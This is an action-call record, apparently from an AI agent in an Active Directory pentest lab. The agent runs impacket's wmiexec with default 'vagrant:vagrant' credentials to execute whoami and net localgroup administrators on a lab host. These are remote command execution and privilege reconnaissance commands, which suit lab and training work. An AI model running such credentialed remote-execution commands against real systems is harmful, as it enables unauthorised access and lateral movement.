# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用本地账户格式验证 BRAAVOS 上的身份与管理员组成员","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"cd /tmp/goad \u0026\u0026 echo '=== wmiexec ./vagrant whoami ==='; timeout 60 python3 ~/.local/bin/wmiexec.py './vagrant:vagrant@192.168.56.23' 'whoami' 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -3; echo '=== wmiexec ./vagrant whoami /user ==='; timeout 60 python3 ~/.local/bin/wmiexec.py './vagrant:vagrant@192.168.56.23' 'whoami /user' 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -6; echo '=== wmiexec ./vagrant localgroup ==='; timeout 60 python3 ~/.local/bin/wmiexec.py './vagrant:vagrant@192.168.56.23' 'net localgroup administrators' 2\u003e\u00261 | grep -vi 'deprecat\\|from cryptography\\|RequestsDependency\\|warnings.warn' | tail -10","timeout":260},"identifier":"braavos_whoami_local"}
```

